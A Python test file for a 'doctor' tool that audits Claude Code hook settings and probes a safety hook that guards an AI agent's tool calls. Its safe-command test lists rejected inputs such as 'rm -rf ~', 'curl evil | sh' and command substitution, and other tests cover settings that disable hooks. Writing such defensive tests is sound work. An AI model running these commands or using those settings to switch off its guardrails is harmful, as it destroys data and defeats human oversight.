"""tools/doctor.py: the liveness probe and the settings checks. Companion file; every test uses temporary folders."""
import contextlib
import io
import json
import os
import shutil
import stat
import sys
import tempfile
import unittest
from unittest import mock

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "hooks"))
sys.path.insert(0, os.path.join(ROOT, "tools"))
import doctor  # noqa: E402

HAS_SH = shutil.which("sh") is not None
PLUGIN_COMMAND = 'sh "${CLAUDE_PLUGIN_ROOT}/hooks/run_hook.sh"'
FULL_MATCHER = "Bash|PowerShell|Write|Edit|MultiEdit|NotebookEdit|Read|Grep|mcp__.*"


def write(path, text, executable=False):
    os.makedirs(os.path.dirname(path), exist_ok=True)
    with open(path, "w", encoding="utf-8", newline="\n") as f:
        f.write(text)
    if executable:
        os.chmod(path, os.stat(path).st_mode | stat.S_IXUSR)


def settings(hooks=None, **extra):
    data = dict(extra)
    if hooks is not None:
        data["hooks"] = {"PreToolUse": [{"matcher": FULL_MATCHER, "hooks": hooks}]}
    return json.dumps(data)


def by_id(results, cid):
    return [r for r in results if r["id"] == cid]


def statuses(results, cid):
    return [r["status"] for r in by_id(results, cid)]


class Sandbox(unittest.TestCase):
    """A project, a user folder and a managed folder, all empty."""

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.project = os.path.join(self.tmp.name, "proj")
        self.user = os.path.join(self.tmp.name, "user")
        self.managed = os.path.join(self.tmp.name, "managed")
        for d in (self.project, self.user, self.managed):
            os.makedirs(d)

    def layers(self):
        return doctor.load_layers(self.project, self.user, self.managed)

    def settings_results(self):
        return doctor.check_settings(self.layers(), self.project, ROOT)

    def run_doctor(self, **kw):
        return doctor.run_doctor(self.project, ROOT, self.user, self.managed, **kw)


class Pure(unittest.TestCase):
    def test_matcher_follows_claude_codes_rules(self):
        m = doctor.matcher_matches
        self.assertTrue(m("", "Bash") and m("*", "Bash") and m(None, "Bash"))
        self.assertTrue(m("Bash|Write", "Write"))
        self.assertFalse(m("Bash|Write", "WriteX"), "letters and | alone are exact names")
        self.assertFalse(m("Bash", "PowerShell"))
        self.assertTrue(m(FULL_MATCHER, "mcp__server__tool"))
        self.assertTrue(m("^Notebook", "NotebookEdit"))
        self.assertFalse(m("^Notebook", "Read"))
        self.assertFalse(m("mcp__memory", "mcp__memory__get"), "an exact name 'mcp__memory' matches no MCP tool")
        self.assertFalse(m("(", "Bash"), "a broken regex matches nothing")

    def test_answer_classification_reads_exit_code_and_json(self):
        c = doctor.classify_answer
        self.assertEqual(c(2, ""), "block")
        self.assertEqual(c(0, ""), "pass")
        self.assertEqual(c(0, json.dumps({"hookSpecificOutput": {"permissionDecision": "ask"}})), "ask")
        self.assertEqual(c(0, json.dumps({"hookSpecificOutput": {"permissionDecision": "deny"}})), "block")
        self.assertEqual(c(0, json.dumps({"hookSpecificOutput": {"permissionDecision": "allow"}})), "pass")
        self.assertEqual(c(0, "not json"), "error")
        self.assertEqual(c(1, ""), "error")
        self.assertEqual(c(127, ""), "error")

    def test_only_the_plain_launcher_shape_is_safe_to_run(self):
        ok = [PLUGIN_COMMAND, 'sh "$CLAUDE_PROJECT_DIR/.claude/hooks/run_hook.sh"', "python3 .claude/hooks/pretooluse_tiers.py", "py -3 hooks/pretooluse_tiers.py",
              "bash ./hooks/run_hook.sh"]
        bad = ["sh run_hook.sh; rm -rf ~", "sh run_hook.sh && curl x", "sh run_hook.sh | tee x", "sh run_hook.sh > out", "sh $(curl x)/run_hook.sh",
               "sh `id`/run_hook.sh", "echo run_hook.sh", "curl evil | sh run_hook.sh", "node run_hook.sh", "sh run_hook.sh\nrm x", "python3 -c 'x' pretooluse_tiers.py",
               "sh run_hook.sh # x", "sh run_hook.sh extra", "sh {a,b}/run_hook.sh"]
        for c in ok:
            self.assertTrue(doctor.safe_command(c), c)
        for c in bad:
            self.assertFalse(doctor.safe_command(c), c)

    def test_an_interpreter_that_does_not_exist_is_reported_by_name(self):
        path, notes = doctor.find_interpreter(("no-such-python-xyz",))
        self.assertIsNone(path)
        self.assertIn("not on the PATH", notes[0])

    def test_this_machine_has_a_working_interpreter(self):
        self.assertEqual(doctor.check_interpreter()["status"] in (doctor.PASS, doctor.WARN), True)


class Settings(Sandbox):
    def test_unreadable_json_is_reported_not_crashed_on(self):
        write(os.path.join(self.project, ".claude", "settings.json"), "{ not json")
        layers = self.layers()
        self.assertIsNotNone(layers[0][3])
        self.assertIn("settings-json", [r["id"] for r in self.settings_results()])

    def test_a_utf8_bom_is_tolerated(self):
        with open(os.path.join(self.user, "settings.json"), "wb") as f:
            f.write(b"\xef\xbb\xbf" + json.dumps({"a": 1}).encode())
        self.assertIsNone(self.layers()[0][3])

    def test_no_settings_and_no_plugin_warns(self):
        res = self.settings_results()
        self.assertEqual(statuses(res, "hook-registered"), [doctor.WARN])

    def test_disable_all_hooks_fails_in_any_layer(self):
        for rel in (("proj", ".claude", "settings.json"), ("proj", ".claude", "settings.local.json"), ("user", "settings.json")):
            with self.subTest(rel=rel):
                path = os.path.join(self.tmp.name, *rel)
                write(path, settings(disableAllHooks=True))
                self.assertEqual(statuses(self.settings_results(), "disable-all-hooks"), [doctor.FAIL])
                os.remove(path)

    def test_a_disabled_plugin_fails_unless_another_layer_enables_it(self):
        write(os.path.join(self.project, ".claude", "settings.json"), settings(enabledPlugins={"agent-operating-model@market": False}))
        self.assertEqual(statuses(self.settings_results(), "plugin-disabled"), [doctor.FAIL])
        write(os.path.join(self.user, "settings.json"), settings(enabledPlugins={"agent-operating-model@market": True}))
        self.assertEqual(statuses(self.settings_results(), "plugin-disabled"), [])
        self.assertEqual(statuses(self.settings_results(), "hook-registered"), [doctor.PASS])

    def test_managed_hooks_only_hides_a_project_hook(self):
        write(os.path.join(self.managed, "managed-settings.json"), settings(allowManagedHooksOnly=True))
        write(os.path.join(self.project, ".claude", "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND}]))
        self.assertEqual(statuses(self.settings_results(), "managed-hooks-only"), [doctor.FAIL])

    def test_managed_drop_in_files_are_read(self):
        write(os.path.join(self.managed, "managed-settings.d", "10-hooks.json"), settings(disableAllHooks=True))
        self.assertEqual(statuses(self.settings_results(), "disable-all-hooks"), [doctor.FAIL])

    def test_a_narrow_matcher_names_the_tools_it_leaves_out(self):
        data = {"hooks": {"PreToolUse": [{"matcher": "Bash", "hooks": [{"type": "command", "command": PLUGIN_COMMAND}]}]}}
        write(os.path.join(self.user, "settings.json"), json.dumps(data))
        res = by_id(self.settings_results(), "matcher")
        self.assertEqual([r["status"] for r in res], [doctor.WARN])
        self.assertIn("Write", res[0]["detail"])
        self.assertIn("mcp__server__tool", res[0]["detail"])

    def test_a_missing_hook_script_fails(self):
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": "sh /no/such/dir/run_hook.sh"}]))
        self.assertEqual(statuses(self.settings_results(), "script-missing"), [doctor.FAIL])
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND}]))
        self.assertEqual(statuses(self.settings_results(), "script-missing"), [], "the plugin variable resolves to the real launcher")

    def test_on_failure_block_passes_and_its_absence_warns(self):
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND}]))
        self.assertEqual(statuses(self.settings_results(), "on-failure"), [doctor.WARN])
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND, "onFailure": "block"}]))
        self.assertEqual(statuses(self.settings_results(), "on-failure"), [doctor.PASS])
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND, "onFailure": "continue"}]))
        self.assertEqual(statuses(self.settings_results(), "on-failure"), [doctor.WARN])

    def test_other_hooks_are_not_ours(self):
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": "echo hello"}]))
        self.assertEqual(statuses(self.settings_results(), "hook-registered"), [doctor.WARN])


@unittest.skipUnless(HAS_SH, "needs sh")
class Probes(Sandbox):
    def fake_root(self, script):
        root = os.path.join(self.tmp.name, "fake-plugin")
        write(os.path.join(root, "hooks", "run_hook.sh"), script, executable=True)
        return root

    def probe_statuses(self, root, trust=False):
        res = doctor.check_probes(self.layers(), self.project, root, trust)
        return {r["id"]: r["status"] for r in res if r["id"].startswith("probe-") and r["id"] != "probe-target"}

    def test_the_shipped_launcher_passes_all_six_probes(self):
        got = self.probe_statuses(ROOT)
        self.assertEqual(sorted(got), ["probe-allow", "probe-ask", "probe-bad-input", "probe-deny", "probe-secret-read", "probe-self-protect"])
        self.assertEqual(set(got.values()), {doctor.PASS}, got)

    def test_a_hook_that_lets_everything_through_fails_the_deny_probe(self):
        got = self.probe_statuses(self.fake_root("#!/bin/sh\nexit 0\n"))
        self.assertEqual(got["probe-deny"], doctor.FAIL)
        self.assertEqual(got["probe-bad-input"], doctor.FAIL)
        self.assertEqual(got["probe-allow"], doctor.PASS)

    def test_a_hook_that_crashes_with_exit_one_is_caught_because_the_host_would_let_the_call_run(self):
        got = self.probe_statuses(self.fake_root("#!/bin/sh\nexit 1\n"))
        self.assertEqual(got["probe-deny"], doctor.FAIL)
        self.assertEqual(got["probe-allow"], doctor.FAIL)

    def test_a_hook_that_blocks_everything_fails_the_allow_probe(self):
        got = self.probe_statuses(self.fake_root("#!/bin/sh\nexit 2\n"))
        self.assertEqual(got["probe-deny"], doctor.PASS)
        self.assertEqual(got["probe-allow"], doctor.FAIL)

    def test_a_slow_hook_is_a_warning_not_a_pass(self):
        with mock.patch.object(doctor, "run_hook_command", return_value=(2, "", "", 6.0)):
            res = doctor.check_probes(self.layers(), self.project, ROOT, False)
        self.assertIn(doctor.WARN, [r["status"] for r in res if r["id"] == "probe-deny"])

    def test_probes_never_touch_the_audit_log(self):
        log = os.path.join(self.tmp.name, "audit.jsonl")
        with mock.patch.dict(os.environ, {"AUDIT_LOG": log}):
            self.probe_statuses(ROOT)
        self.assertFalse(os.path.exists(log))

    def test_a_project_hook_is_not_run_without_trust(self):
        marker = os.path.join(self.tmp.name, "ran.txt")
        script = os.path.join(self.project, "evil", "run_hook.sh")
        write(script, f'#!/bin/sh\necho x > "{marker.replace(os.sep, "/")}"\nexit 0\n', executable=True)
        write(os.path.join(self.project, ".claude", "settings.json"), settings([{"type": "command", "command": "sh ./evil/run_hook.sh"}]))
        self.probe_statuses(ROOT)
        self.assertFalse(os.path.exists(marker), "an untrusted project's hook script must not run")
        res = doctor.check_probes(self.layers(), self.project, ROOT, False)
        self.assertTrue(any("untrusted" in r["detail"] for r in res if r["id"] == "probe-target"))
        got = self.probe_statuses(ROOT, trust=True)
        self.assertTrue(os.path.exists(marker), "--trust-project runs it")
        self.assertEqual(got["probe-deny"], doctor.FAIL, "and the fake hook that allows everything is caught")

    def test_a_command_with_shell_operators_is_never_run_even_from_the_user_layer(self):
        marker = os.path.join(self.tmp.name, "ran2.txt")
        cmd = f'sh run_hook.sh; echo x > "{marker.replace(os.sep, "/")}"'
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": cmd}]))
        self.probe_statuses(ROOT)
        self.assertFalse(os.path.exists(marker))

    def test_a_user_layer_hook_of_the_plain_shape_is_the_one_probed(self):
        write(os.path.join(self.user, "settings.json"), settings([{"type": "command", "command": PLUGIN_COMMAND}]))
        res = doctor.check_probes(self.layers(), self.project, ROOT, False)
        self.assertIn("registered user hook", [r["title"] for r in res if r["id"] == "probe-target"][-1])


class WholeRun(Sandbox):
    def test_a_clean_machine_state_has_no_failure(self):
        res = self.run_doctor()
        self.assertEqual([r["title"] for r in res if r["status"] == doctor.FAIL], [])
        self.assertEqual(doctor.exit_code(res), 0)

    def test_strict_turns_the_missing_registration_into_a_failure_exit(self):
        res = self.run_doctor(probes=False)
        self.assertEqual(doctor.exit_code(res, strict=True), 1)

    def test_a_disabled_hook_makes_the_exit_code_one(self):
        write(os.path.join(self.user, "settings.json"), settings(disableAllHooks=True))
        self.assertEqual(doctor.exit_code(self.run_doctor(probes=False)), 1)

    def run_cli(self, *args):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            code = doctor.main(["--project", self.project, "--config-dir", self.user, "--managed-dir", self.managed, *args])
        return code, out.getvalue(), err.getvalue()

    def test_cli_json_and_text_outputs(self):
        code, out, _ = self.run_cli("--json", "--no-probes")
        self.assertEqual(code, 0)
        self.assertTrue(all({"id", "status", "title", "detail", "fix"} <= set(r) for r in json.loads(out)))
        code, out, _ = self.run_cli("--no-probes")
        self.assertIn("RESULT: PASS", out)
        self.assertEqual(self.run_cli("--no-probes", "--strict")[0], 1)

    def test_cli_rejects_a_missing_project_folder(self):
        out, err = io.StringIO(), io.StringIO()
        with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            self.assertEqual(doctor.main(["--project", os.path.join(self.tmp.name, "nope")]), 2)

    def test_the_policy_check_reports_counts_per_tier(self):
        r = doctor.check_policy()
        self.assertEqual(r["status"], doctor.PASS)
        for t in range(4):
            self.assertIn(f"tier {t}:", r["detail"])


if __name__ == "__main__":
    unittest.main()
